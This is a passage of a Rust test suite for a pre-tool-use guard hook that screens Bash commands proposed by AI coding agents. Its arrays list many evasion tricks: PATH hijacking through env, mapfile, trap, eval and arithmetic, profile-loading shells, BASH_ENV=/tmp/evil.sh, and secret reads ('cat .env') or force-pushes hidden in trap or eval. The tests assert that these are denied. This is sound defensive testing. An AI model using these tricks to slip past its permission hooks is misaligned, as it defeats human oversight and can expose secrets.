            format!("echo ok > \"${{PATH:={old_dir_s}}}\" && git backfill -am x"),
            format!("for PATH in {old_dir_s}; do git backfill -am x; done"),
            format!("env PATH={old_dir_s} git backfill -am x"),
            "env -u PATH git backfill -am x".to_owned(),
            format!("env -P {old_dir_s} git backfill -am x"),
            "command -p git backfill -am x".to_owned(),
            "exec -c git backfill -am x".to_owned(),
            format!("hash -p {old_git_s} git && git backfill -am x"),
            format!("PATH={old_dir_s}:$PATH bash -c 'git backfill -am x'"),
            format!("env PATH={old_dir_s} bash -lc 'git backfill -am x'"),
        ] {
            let (strict_dec, _) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny PATH-modified git backfill: {cmd}"));
            assert_eq!(strict_dec, "deny", "cmd={cmd}");

            let (open_dec, _) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must ask on PATH-modified git backfill: {cmd}"));
            assert_eq!(open_dec, "ask", "cmd={cmd}");

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny PATH-modified git backfill ({cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // Argv array unwrapping must preserve env PATH=... / env -u PATH / env -P!
        for (label, argv_cmd) in [
            (
                "env PATH",
                json!([
                    "env",
                    format!("PATH={old_dir_s}"),
                    "bash",
                    "-lc",
                    "git backfill -am x"
                ]),
            ),
            (
                "env -u PATH",
                json!(["env", "-u", "PATH", "bash", "-lc", "git backfill -am x"]),
            ),
            (
                "env -P",
                json!(["env", "-P", old_dir_s, "bash", "-lc", "git backfill -am x"]),
            ),
        ] {
            let p = json!({
                "cwd": dirty_s,
                "tool_name": "Bash",
                "tool_input": { "cmd": argv_cmd }
            });
            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &p,
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny argv PATH override ({label}): {e}"));
            assert_eq!(
                cx_v["hookSpecificOutput"]["permissionDecision"], "deny",
                "label={label}"
            );
        }

        // Inherited relative PATH entry (e.g. `.:<new_path>`) can resolve a different git after `cd` -> fail closed!
        let rel_path = format!(".:{new_path}");
        let (rel_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "git backfill -am x"),
            &[("PATH", &rel_path)],
        ))
        .expect("relative PATH entry before git must fail closed");
        assert_eq!(rel_dec, "deny");

        // Controls: unchanged PATH, scoped inline PATH on non-special builtin, subshell PATH, and exact abs live git exe ALLOW!
        for benign in [
            "git status".to_owned(),
            "git backfill -am ok".to_owned(),
            format!("PATH={old_dir_s} echo hi && git status"),
            format!("(PATH={old_dir_s}; echo hi) && git status"),
            format!("PATH={old_dir_s} {new_git_s} status"),
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &ag_commit_payload(&dirty_repo, &benign),
                    &[("PATH", &new_path)],
                ))
                .is_none(),
                "benign PATH control must allow: {benign}"
            );
        }
    }
}

#[test]
fn terra_r18_mapfile_readarray_and_login_shell_startup_profiles() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let clean_repo = tmp.path().join("clean-repo");
    let dirty_repo = tmp.path().join("dirty-repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [
        (&clean_repo, false),
        (&dirty_repo, true),
        (&open_repo, false),
    ] {
        fs::create_dir_all(dir.join("src")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let new_git_dir = tmp.path().join("new-git-bin");
        let old_git_dir = tmp.path().join("old-git-bin");
        fs::create_dir_all(&new_git_dir).unwrap();
        fs::create_dir_all(&old_git_dir).unwrap();
        let new_git = new_git_dir.join("git");
        let old_git = old_git_dir.join("git");
        fs::write(
            &new_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\nbackfill\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::write(
            &old_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::set_permissions(&new_git, fs::Permissions::from_mode(0o755)).unwrap();
        fs::set_permissions(&old_git, fs::Permissions::from_mode(0o755)).unwrap();

        let base_path = std::env::var("PATH").unwrap_or_default();
        let new_path = format!("{}:{base_path}", new_git_dir.display());
        let old_dir_s = old_git_dir.to_str().unwrap();
        let dirty_s = dirty_repo.to_str().unwrap();
        let open_s = open_repo.to_str().unwrap();
        let path_file = tmp.path().join("path-file");
        fs::write(&path_file, format!("{old_dir_s}\n")).unwrap();
        let pf_s = path_file.to_str().unwrap();

        // 1. `mapfile`, `readarray`, `read -raPATH`, `getopts`, `select`, `coproc`, `source`/`.`/`eval`, fn shadow!
        for cmd in [
            format!("mapfile -t PATH < {pf_s} && git backfill -am x"),
            format!("readarray -t PATH < {pf_s} && git backfill -am x"),
            format!("mapfile -tn 1 PATH < {pf_s} && git backfill -am x"),
            format!("mapfile -tn1 PATH < {pf_s} && git backfill -am x"),
            format!("mapfile -d '' -t PATH < {pf_s} && git backfill -am x"),
            format!("mapfile -t -- PATH < {pf_s} && git backfill -am x"),
            format!("mapfile -t GIT_INDEX_FILE < {pf_s} && git commit -m x"),
            format!("mapfile -t CDPATH < {pf_s} && cd repo && git commit -am x"),
            format!("mapfile -t \"$VAR\" < {pf_s} && git backfill -am x"),
            format!("mapfile -C mycb -c 1 LINES < {pf_s} && git backfill -am x"),
            format!("read -raPATH < {pf_s} && git backfill -am x"),
            "getopts x PATH -x && git backfill -am x".to_owned(),
            "getopts x GIT_INDEX_FILE -x && git commit -m x".to_owned(),
            format!("select PATH in {old_dir_s}; do git backfill -am x; break; done"),
            "coproc PATH { :; } && git backfill -am x".to_owned(),
            "source ./helper.sh && git backfill -am x".to_owned(),
            ". ./helper.sh && git backfill -am x".to_owned(),
            format!("eval 'PATH={old_dir_s}' && git backfill -am x"),
            "git() { :; }\ngit backfill -am x".to_owned(),
        ] {
            let (strict_dec, _) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny R18 builtin/shadow cmd: {cmd}"));
            assert_eq!(strict_dec, "deny", "cmd={cmd}");

            let (open_dec, _) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must ask on R18 builtin/shadow cmd: {cmd}"));
            assert_eq!(open_dec, "ask", "cmd={cmd}");

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny R18 builtin/shadow cmd ({cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // `coproc git commit -am x` must still screen dirty_repo (deny even in open AG if dirty)!
        let (coproc_dec, _) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "coproc git commit -am x"),
            &[("PATH", &new_path)],
        ))
        .expect("coproc git commit must deny in dirty_repo");
        assert_eq!(coproc_dec, "deny");

        // Benign `mapfile`/`readarray`/`getopts` controls must still ALLOW!
        for benign in [
            "mapfile -t < /dev/null && git status",
            "mapfile -t LINES < /dev/null && git status",
            "readarray -n 5 -t LINES < /dev/null && git status",
            "getopts ab: opt -a && git status",
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &ag_commit_payload(&dirty_repo, benign),
                    &[("PATH", &new_path)],
                ))
                .is_none(),
                "benign mapfile/readarray/getopts control must allow: {benign}"
            );
        }

        // 2. Login / interactive / startup-profile inline shells & argv wrappers!
        for cmd in [
            "bash -lc 'git backfill -am x'",
            "bash --login -c 'git backfill -am x'",
            "bash -elc 'git backfill -am x'",
            "bash -ic 'git backfill -am x'",
            "bash --interactive -c 'git backfill -am x'",
            "bash -lic 'git backfill -am x'",
            "bash -lc 'git commit -am ok'",
            "sh -lc 'git backfill -am x'",
            "sh -ic 'git backfill -am x'",
            "dash -lc 'git backfill -am x'",
            "zsh -c 'git backfill -am x'",
            "zsh -lc 'git backfill -am x'",
            "zsh -o login -c 'git backfill -am x'",
            "exec -l bash -c 'git backfill -am x'",
            "exec -a -bash bash -c 'git backfill -am x'",
            "env -a -bash bash -c 'git backfill -am x'",
            "bash -O expand_aliases -c 'git backfill -am x'",
            "BASH_ENV=/tmp/evil.sh bash -c 'git backfill -am x'",
        ] {
            let (strict_dec, _) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny profile-loading shell: {cmd}"));
            assert_eq!(strict_dec, "deny", "cmd={cmd}");

            let (open_dec, _) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must ask on profile-loading shell: {cmd}"));
            assert_eq!(open_dec, "ask", "cmd={cmd}");

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny profile-loading shell ({cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // `bash -O nullglob -c 'git commit -am x'` must parse past `-O nullglob` and screen dirty_repo!
        let (opt_o_dec, opt_o_reason) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "bash -O nullglob -c 'git commit -am x'"),
            &[],
        ))
        .expect("bash -O nullglob -c must screen dirty_repo");
        assert_eq!(opt_o_dec, "deny");
        assert!(
            opt_o_reason.contains("store_unwrap"),
            "reason={opt_o_reason}"
        );

        // Argv-array path must NOT strip profile-loading shell wrappers!
        for (label, argv_cmd) in [
            ("bash -lc", json!(["bash", "-lc", "git backfill -am x"])),
            (
                "env FOO=1 bash -lc",
                json!(["env", "FOO=1", "bash", "-lc", "git backfill -am x"]),
            ),
            (
                "bash --login -c",
                json!(["bash", "--login", "-c", "git backfill -am x"]),
            ),
            ("bash -ic", json!(["bash", "-ic", "git backfill -am x"])),
            ("sh -lc", json!(["sh", "-lc", "git backfill -am x"])),
            ("zsh -c", json!(["zsh", "-c", "git backfill -am x"])),
            (
                "exec -l bash -c",
                json!(["exec", "-l", "bash", "-c", "git backfill -am x"]),
            ),
            (
                "env -a -bash bash -c",
                json!(["env", "-a", "-bash", "bash", "-c", "git backfill -am x"]),
            ),
        ] {
            let p = json!({
                "cwd": dirty_s,
                "tool_name": "Bash",
                "tool_input": { "cmd": argv_cmd }
            });
            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &p,
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny argv profile shell ({label}): {e}"));
            assert_eq!(
                cx_v["hookSpecificOutput"]["permissionDecision"], "deny",
                "label={label}"
            );
        }

        // Non-git commands inside `bash -lc` and suppressed-profile shells MUST still ALLOW (zero FP)!
        for benign in [
            "bash -lc 'echo hi'",
            "bash -lc 'echo hi' && git status",
            "bash -c 'git status'",
            "bash --noprofile -lc 'git status'",
            "bash --norc -ic 'git status'",
            "bash --noprofile --norc -lic 'git status'",
            "sh -c 'git status'",
            "zsh -f --no-globalrcs -c 'git status'",
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &ag_commit_payload(&dirty_repo, benign),
                    &[("PATH", &new_path)],
                ))
                .is_none(),
                "benign non-git/suppressed-profile control must allow: {benign}"
            );
        }
        for benign_argv in [
            json!(["bash", "-lc", "echo hi"]),
            json!(["env", "FOO=1", "bash", "-c", "git status"]),
            json!(["env", "FOO=1", "bash", "--noprofile", "-lc", "git status"]),
            json!([
                "env",
                "-C",
                clean_repo.to_str().unwrap(),
                "bash",
                "-c",
                "git commit -am ok"
            ]),
        ] {
            let p = json!({
                "cwd": dirty_s,
                "tool_name": "Bash",
                "tool_input": { "cmd": benign_argv }
            });
            let out = run_codex(&home, &dirty_repo, "pre-tool-use", &p, &[]);
            assert!(
                out.stdout.is_empty(),
                "benign argv control must allow: {benign_argv} got={}",
                String::from_utf8_lossy(&out.stdout)
            );
        }

        // Policy guard still denies secret reads inside `bash -lc`!
        let (pol_dec, pol_reason) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "bash -lc 'cat .env'"),
            &[("PATH", &new_path)],
        ))
        .expect("bash -lc cat .env must still trigger policy guard");
        assert_eq!(pol_dec, "deny");
        assert!(pol_reason.contains("Policy guard"), "reason={pol_reason}");
    }
}

#[test]
fn terra_r19_trap_handlers_namerefs_and_builtin_wrappers() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let clean_repo = tmp.path().join("clean-repo");
    let dirty_repo = tmp.path().join("dirty-repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [
        (&clean_repo, false),
        (&dirty_repo, true),
        (&open_repo, false),
    ] {
        fs::create_dir_all(dir.join("src")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let new_git_dir = tmp.path().join("new-git-bin");
        fs::create_dir_all(&new_git_dir).unwrap();
        let new_git = new_git_dir.join("git");
        fs::write(
            &new_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\nbackfill\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::set_permissions(&new_git, fs::Permissions::from_mode(0o755)).unwrap();

        let base_path = std::env::var("PATH").unwrap_or_default();
        let new_path = format!("{}:{base_path}", new_git_dir.display());
        let dirty_s = dirty_repo.to_str().unwrap();
        let open_s = open_repo.to_str().unwrap();
        let path_file = tmp.path().join("path-file");
        fs::write(&path_file, "/nonexistent-old-git\n").unwrap();
        let pf_s = path_file.to_str().unwrap();

        // 1. Policy guard MUST deny forbidden commands inside `trap` and `eval` even in open repo!
        for policy_cmd in [
            "trap 'git push --force' EXIT && true",
            "trap -- 'git push --force' EXIT && true",
            "trap 'cat .env' EXIT && true",
            "builtin -- trap 'git push --force' EXIT && true",
            "eval 'git push --force'",
            "eval git push --force",
            "eval 'cat .env'",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, policy_cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must deny policy cmd in trap/eval: {policy_cmd}"));
            assert_eq!(dec, "deny", "cmd={policy_cmd}");
            assert!(
                reason.contains("Policy guard"),
                "cmd={policy_cmd} reason={reason}"
            );

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": policy_cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny policy cmd ({policy_cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // 2. Trap commits/DEBUG mutations, namerefs, exported funcs, subscripted PATH[0], (( PATH=1 )), wrappers!
        for cmd in [
            "trap 'git commit -am x' EXIT && true".to_owned(),
            "trap 'git commit -am x' EXIT".to_owned(),
            "trap 'PATH=/example' DEBUG && git status".to_owned(),
            "trap 'PATH=/example' DEBUG && git backfill -am x".to_owned(),
            "trap 'cd /dirty' ERR && git commit -am x".to_owned(),
            "trap \"$CMD\" EXIT && git status".to_owned(),
            "eval 'git commit -am x'".to_owned(),
            "declare -n REF=PATH && printf -v REF %s /example && git status".to_owned(),
            "typeset -n REF=PATH && git backfill -am x".to_owned(),
            "local -n REF=PATH && git status".to_owned(),
            "declare -gn REF && git status".to_owned(),
            "typeset -T PATH path && git status".to_owned(),
            "declare \"$F\" REF=PATH && git status".to_owned(),
            "export -f foo && git status".to_owned(),
            "declare -fx foo && git status".to_owned(),
            "printf -v 'PATH[0]' %s /example && git status".to_owned(),
            "read 'PATH[0]' <<< /example && git status".to_owned(),
            "unset 'PATH[0]' && git status".to_owned(),
            "(( PATH = 1 )) && git status".to_owned(),
            "(( PATH++ )) && git status".to_owned(),
            "for (( PATH = 0; PATH < 1; PATH++ )); do git status; done".to_owned(),
            format!("builtin -- mapfile -t PATH < {pf_s} && git backfill -am x"),
            "builtin -- declare -n REF=PATH && git status".to_owned(),
            "builtin -- trap 'git commit -am x' EXIT && true".to_owned(),
            "noglob trap 'git commit -am x' EXIT && true".to_owned(),
        ] {
            let (strict_dec, _) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny R19 cmd: {cmd}"));
            assert_eq!(strict_dec, "deny", "cmd={cmd}");

            let (open_dec, _) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, &cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must ask on R19 cmd: {cmd}"));
            assert_eq!(open_dec, "ask", "cmd={cmd}");

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny R19 cmd ({cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // Dynamic `trap "$CMD" EXIT && true` (no git) must still deny in strict AG/Codex!
        let (dyn_trap_dec, dyn_trap_reason) = parse_decision(&run_ag(
            &home,
            &dirty_repo,
            "pre-tool-use",
            &ag_commit_payload(&dirty_repo, "trap \"$CMD\" EXIT && true"),
            &[("PATH", &new_path)],
        ))
        .expect("dynamic trap must deny in strict repo");
        assert_eq!(dyn_trap_dec, "deny");
        assert!(
            dyn_trap_reason.contains("ambiguous"),
            "reason={dyn_trap_reason}"
        );

        // `builtin -- cd <dirty>` and `time -p git commit -am x` must still screen dirty_repo!
        for direct in [
            format!("builtin -- cd {dirty_s} && git commit -am x"),
            format!("command -- cd {dirty_s} && git commit -am x"),
            "time -p git commit -am x".to_owned(),
        ] {
            let start_dir = if direct.starts_with("time") {
                &dirty_repo
            } else {
                &clean_repo
            };
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                start_dir,
                "pre-tool-use",
                &ag_commit_payload(start_dir, &direct),
                &[],
            ))
            .unwrap_or_else(|| panic!("wrapper cmd must screen dirty_repo: {direct}"));
            assert_eq!(dec, "deny", "cmd={direct}");
            assert!(
                reason.contains("store_unwrap"),
                "cmd={direct} reason={reason}"
            );
        }

        // Controls: benign read-only/reset/ignore traps, cleanup trap without git, benign arith, `command -v cd` ALLOW!
        for benign in [
            "trap && git status",
            "trap -l && git status",
            "trap -p EXIT && git status",
            "trap - EXIT && git status",
            "trap -- - EXIT && git status",
            "trap '' INT && git status",
            "trap -- '' INT && git status",
            "trap 0 EXIT && git status",
            "trap EXIT && git status",
            "trap 'rm -f /tmp/my.lock' EXIT && echo ok",
            "(( x = 1 )) && git status",
            "command -v cd && git status",
            "declare -r FOO=1 && git status",
        ] {
            assert!(
                parse_decision(&run_ag(
                    &home,
                    &dirty_repo,
                    "pre-tool-use",
                    &ag_commit_payload(&dirty_repo, benign),
                    &[("PATH", &new_path)],
                ))
                .is_none(),
                "benign R19 control must allow: {benign}"
            );
        }
    }
}

#[test]
fn terra_r20_brace_expansion_trap_and_recursive_arith_eval() {
    let tmp = TempDir::new().expect("tempdir");
    let home = tmp.path().join("home");
    fs::create_dir_all(&home).unwrap();

    let dirty_repo = tmp.path().join("dirty-repo");
    let open_repo = tmp.path().join("open-repo");

    for (dir, is_strict) in [(&dirty_repo, true), (&open_repo, false)] {
        fs::create_dir_all(dir.join("src")).unwrap();
        if is_strict {
            fs::create_dir_all(dir.join(".myelum")).unwrap();
            fs::write(dir.join(".myelum/guard-strict"), "").unwrap();
        }
        run_git_checked(dir, &["init", "-q"]);
        run_git_checked(dir, &["config", "user.email", "t@example.test"]);
        run_git_checked(dir, &["config", "user.name", "Test"]);
        fs::write(dir.join("src/lib.rs"), "pub fn ok() -> i32 { 1 }\n").unwrap();
        run_git_checked(dir, &["add", "src/lib.rs"]);
        run_git_checked(dir, &["commit", "-q", "-m", "init"]);
    }
    fs::write(
        dirty_repo.join("src/lib.rs"),
        "pub fn ok() -> i32 { Some(1).unwrap() }\n",
    )
    .unwrap();

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let new_git_dir = tmp.path().join("new-git-bin");
        fs::create_dir_all(&new_git_dir).unwrap();
        let new_git = new_git_dir.join("git");
        fs::write(
            &new_git,
            "#!/bin/sh\nif [ \"$1\" = \"--list-cmds=builtins\" ]; then\n  printf 'status\\ndiff\\nlog\\nshow\\nbackfill\\n'\n  exit 0\nfi\nexit 1\n",
        )
        .unwrap();
        fs::set_permissions(&new_git, fs::Permissions::from_mode(0o755)).unwrap();

        let base_path = std::env::var("PATH").unwrap_or_default();
        let new_path = format!("{}:{base_path}", new_git_dir.display());
        let open_s = open_repo.to_str().unwrap();

        // 1. Brace-expanded trap policy bypass MUST deny in open AG, strict AG, and Codex!
        for policy_cmd in [
            "trap {'git push --force',EXIT} && true",
            "trap {\"git push --force\",EXIT} && true",
            "trap {git\\ push\\ --force,EXIT} && true",
            "trap {--,'git push --force',EXIT} && true",
            "trap {$'git push --force',EXIT} && true",
            "cat {.env,README.md}",
        ] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, policy_cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must deny brace-expanded policy cmd: {policy_cmd}"));
            assert_eq!(dec, "deny", "cmd={policy_cmd}");
            assert!(
                reason.contains("Policy guard"),
                "cmd={policy_cmd} reason={reason}"
            );

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": policy_cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny brace policy cmd ({policy_cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // 2. Brace-expanded trap commit, command/arg brace expansion, `shopt -sq`, and recursive arithmetic eval!
        for cmd in [
            "trap {'git commit -am x',EXIT} && true",
            "{'git',commit,-am,x}",
            "git {status,commit} -am x",
            "export {A,PATH}=/alt && git status",
            "declare {-n,REF=PATH} && git status",
            "mapfile -t {A,PATH} < /dev/null && git status",
            "shopt -sq expand_aliases && git status",
            "X='PATH=1' && (( X )) && git status",
            "X='PATH=1' && (( Y = X )) && git status",
            "X='PATH=1' && (( X += 1 )) && git status",
            "X='PATH=1' && : $(( X )) && git status",
            "X='PATH=1' && echo ok > \"$(( X ))\" && git status",
            "X='PATH=1' && let X && git status",
            "X='PATH=1' && declare -i Y=X && git status",
            "X='PATH=1' && declare -i Y && Y=X && git status",
            "X='PATH=1' && [[ X -eq 0 ]] && git status",
            "X='PATH=1' && [[ -v A[X] ]] && git status",
            "X='PATH=1' && [ -v 'A[X]' ] && git status",
            "X='PATH=1' && : \"${A:X}\" && git status",
            "X='PATH=1' && : \"${A:0:X}\" && git status",
            "X='PATH=1' && A[X]=1 && git status",
            "X='PATH=1' && : \"${A[X]}\" && git status",
            "X='PATH=1' && unset 'A[X]' && git status",
            "X='PATH=1' && printf -v 'A[X]' %s 1 && git status",
            "X='PATH=1' && : \"$[ X ]\" && git status",
            "X='PATH=1' && : \"${@:X}\" && git status",
            "X='PATH=1' && T='A[X]' && : \"${!T}\" && git status",
            "X='PATH=1' && A=( [X]=1 ) && git status",
            "X='PATH=1' && if (( X )); then git status; fi",
            // R21: direct tracked-var LHS writes inside arithmetic & nested `${...}` in subscripts.
            "A=abcdef && echo \"${A:PATH=1}\" && git status",
            "A=abcdef && echo \"${A:0:PATH=1}\" && git status",
            "echo \"${A[PATH=1]}\" && git status",
            "A[PATH=1]=0 && git status",
            "declare 'A[PATH=1]=0' && git status",
            "[[ PATH=1 -eq 0 ]] && git status",
            "[[ -v A[PATH=1] ]] && git status",
            "A=( [PATH=1]=0 ) && git status",
            "echo \"${A[${B:-PATH=1}]}\" && git status",
            "(( BASH_ENV = 1 )) && bash -c 'git status'",
            "X='BASH_ENV=1' && (( X )) && bash -c 'git status'",
        ] {
            let (strict_dec, _) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny R20 cmd: {cmd}"));
            assert_eq!(strict_dec, "deny", "cmd={cmd}");

            let (open_dec, _) = parse_decision(&run_ag(
                &home,
                &open_repo,
                "pre-tool-use",
                &ag_commit_payload(&open_repo, cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("open AG must ask on R20 cmd: {cmd}"));
            assert_eq!(open_dec, "ask", "cmd={cmd}");

            let cx_v: Value = serde_json::from_slice(
                &run_codex(
                    &home,
                    &open_repo,
                    "pre-tool-use",
                    &json!({
                        "cwd": open_s,
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd }
                    }),
                    &[("PATH", &new_path)],
                )
                .stdout,
            )
            .unwrap_or_else(|e| panic!("Codex must deny R20 cmd ({cmd}): {e}"));
            assert_eq!(cx_v["hookSpecificOutput"]["permissionDecision"], "deny");
        }

        // Strict AG must also deny dynamic glob command position & zsh `=(...)` process substitution!
        for amb_cmd in ["/usr/bin/g?t status", "cat =(echo hi)"] {
            let (dec, reason) = parse_decision(&run_ag(
                &home,
                &dirty_repo,
                "pre-tool-use",
                &ag_commit_payload(&dirty_repo, amb_cmd),
                &[("PATH", &new_path)],
            ))
            .unwrap_or_else(|| panic!("strict AG must deny ambiguous R20 cmd: {amb_cmd}"));
            assert_eq!(dec, "deny", "cmd={amb_cmd}");
            assert!(
                reason.contains("ambiguous"),
                "cmd={amb_cmd} reason={reason}"
            );
        }

        // Benign controls: compound `{ ... }`, `{}`, `HEAD@{1}`, pure numeric arith, `$#`/`$?`, non-git `(( i++ ))` ALLOW!
        for benign in [
            "{ echo a,b; } && git status",
            "find . -maxdepth 1 -exec echo {} +",
            "git show HEAD@{1}",
            "(( 1 + 2 )) && git status",
